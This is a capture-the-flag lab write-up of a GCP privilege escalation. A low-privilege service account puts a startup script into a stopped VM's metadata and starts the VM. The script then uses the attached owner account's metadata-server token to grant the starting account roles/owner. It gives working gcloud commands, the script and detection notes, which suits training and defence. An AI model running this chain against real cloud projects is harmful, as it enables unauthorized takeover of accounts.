# Solution: Compute Engine Stopped VM Metadata Inject + Start with actAs to Admin

A Compute Engine VM runs as whatever service account is attached to it, and from inside the VM that identity's OAuth token is handed out freely by the metadata server at `http://metadata.google.internal`. That design is convenient for workloads, but it turns control over a VM's boot behavior into control over the VM's identity. If you can make a VM execute code you wrote, that code runs with the attached service account's full permissions.

GCP guards this with `iam.serviceAccounts.actAs` — the analog of AWS `iam:PassRole`. You are supposed to need actAs on a service account before you can hand its identity to a VM. The subtle part is *when* that check fires on Compute Engine: it is enforced asynchronously when you set instance metadata, not synchronously at the moment of the API call. So the real toxic combination is a principal that holds actAs on a privileged service account plus the ability to set a VM's `startup-script` metadata and start that VM.

This lab is the stopped-instance variant of the "create a new VM" technique. Instead of provisioning a fresh instance, you abuse one that already exists: a VM that Terraform created with a `roles/owner` service account attached and then left `TERMINATED`. A dormant, stopped VM looks harmless in most inventories, but whoever can inject metadata and start it inherits that owner identity on boot. `compute.instances.start` only works on a stopped instance, and unlike `reset` it causes no service interruption — the instance was already off.

## The Challenge

You are operating as `pl-prod-cmp003-start`, a service account with no project-level roles of its own. Through minimal custom roles it has been granted exactly three things that matter:

- `iam.serviceAccounts.actAs` on `pl-prod-cmp003-target` only (SA-scoped — invisible in the project IAM policy)
- `compute.instances.setMetadata` at the project level
- `compute.instances.start` at the project level

In the project sits `pl-cmp003-target-vm`, an `e2-micro` instance that is `TERMINATED` with `pl-prod-cmp003-target` attached. That target service account holds `roles/owner`. Your goal is to reach the CTF flag stored in Secret Manager (`pl-gcp-compute-003-flag`), which `pl-prod-cmp003-start` cannot currently read.

The demo impersonates the starting service account through a `serviceAccountTokenCreator` grant Terraform gave your deployer identity, so there are no static keys — every call below runs with `--impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com`.

## Reconnaissance

First, confirm who you are and that you are genuinely unprivileged. Mint a token as the starting service account and check that it cannot read the flag:

```bash
gcloud auth print-access-token \
    --impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com

gcloud secrets versions access latest --secret=pl-gcp-compute-003-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

Now look for the escalation primitive. Enumerate service accounts and inspect which ones you can act as, and find stopped VMs and the identities attached to them:

```bash
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com

gcloud iam service-accounts get-iam-policy \
    pl-prod-cmp003-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com

gcloud compute instances list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com
```

You will find that `pl-cmp003-target-vm` is `TERMINATED` and runs as `pl-prod-cmp003-target`, and that `pl-prod-cmp003-target` holds `roles/owner`. That is the whole path: you hold actAs on the exact service account attached to a stoppable VM.

## Exploitation

The key insight is that you never need to see the target service account's token yourself. You put the entire escalation inside a startup script that the VM runs as root on boot, where the token is available locally from the metadata server. The script reads the project's current IAM policy, appends your starting service account to `roles/owner` (preserving existing bindings), and writes it back with `setIamPolicy` — all authenticated as the target service account.

Build that startup script. Conceptually it does:

```bash
#!/bin/bash
# Runs as root at VM boot, acting as the attached target_sa.
METADATA_URL="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
TOKEN=$(curl -s -H "Metadata-Flavor: Google" "$METADATA_URL" | python3 -c "import sys,json;print(json.load(sys.stdin)['access_token'])")

# Read current project policy as target_sa, add starting_sa to roles/owner, write it back.
CURRENT=$(curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:getIamPolicy")
# ... append serviceAccount:pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com to roles/owner ...
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d "$NEW_BODY" \
  "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy"
```

Now inject it into the stopped VM's metadata. This is the step where `actAs` on the attached service account is enforced — asynchronously, on the backing zone operation:

```bash
gcloud compute instances add-metadata pl-cmp003-target-vm \
    --zone=REGION-a \
    --metadata-from-file=startup-script=/tmp/startup.sh \
    --impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com \
    --project=PROJECT_ID
```

With the raw API, `setMetadata` requires the current metadata fingerprint (optimistic concurrency) and returns a `RUNNING` operation; poll the zone operation to confirm the asynchronous `actAs` check passed. The `gcloud` path hides both details.

Then start the stopped VM so the script runs on boot. `compute.instances.start` requires the instance to be `TERMINATED`/`SUSPENDED` — which it is:

```bash
gcloud compute instances start pl-cmp003-target-vm \
    --zone=REGION-a \
    --impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com \
    --project=PROJECT_ID
```

The VM boots, reads the target service account's token from its own metadata server, and performs the `setIamPolicy` mutation as `roles/owner`. The token never leaves the instance, so there is nothing for a network-egress control to catch and no attacker-controlled callback endpoint involved.

## Verification

Wait for the VM to boot and the startup script to run (roughly 90-150 seconds), then confirm the IAM mutation landed by reading the project policy:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
# Should now include: "serviceAccount:pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com"
```

Once your starting service account appears in the `roles/owner` binding, the escalation is complete — you now hold full administrative control of the project with your own credentials, no stolen token required. If the binding is not yet visible, the VM may still be booting; you can inspect `/var/log/pl-cmp003-setiam.log` on the instance to see the startup script's progress.

## Capture the Flag

With `roles/owner` now attached to the starting service account, read the flag using its own (newly elevated) credentials. `roles/owner` natively includes `secretmanager.versions.access`, so no separate Secret Manager grant is needed:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-compute-003-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp003-start@PROJECT_ID.iam.gserviceaccount.com
```

The same command that returned `PERMISSION_DENIED` during reconnaissance now returns the flag value. Nothing about the starting service account's identity changed — only its project IAM bindings did. That is the whole point: the on-VM `setIamPolicy` call granted this exact principal `roles/owner`, so its ordinary impersonated token is now an owner's token.

## What Happened

You started as a service account with no project roles and ended as a project owner by chaining three narrowly-scoped permissions. `iam.serviceAccounts.actAs` on the target service account let you attach its identity to a workload; `compute.instances.setMetadata` let you supply the code that workload would run; and `compute.instances.start` let you execute that code on a dormant VM that already carried the `roles/owner` identity. The asynchronous enforcement of `actAs` at `setMetadata` time, combined with the metadata server freely vending the attached service account's token to on-VM code, turned "can modify a stopped VM's boot script" into "can act as `roles/owner`."

In a real environment this is especially dangerous because the attack is self-contained and quiet: the privileged token never leaves the instance, there is no exfiltration to detect, and a long-idle `TERMINATED` VM running as a privileged service account rarely draws attention in inventory reviews. The detection point is the IAM policy change — a new `roles/owner` member added by a VM-attached service account moments after that VM was started by a principal that could not otherwise act as it.
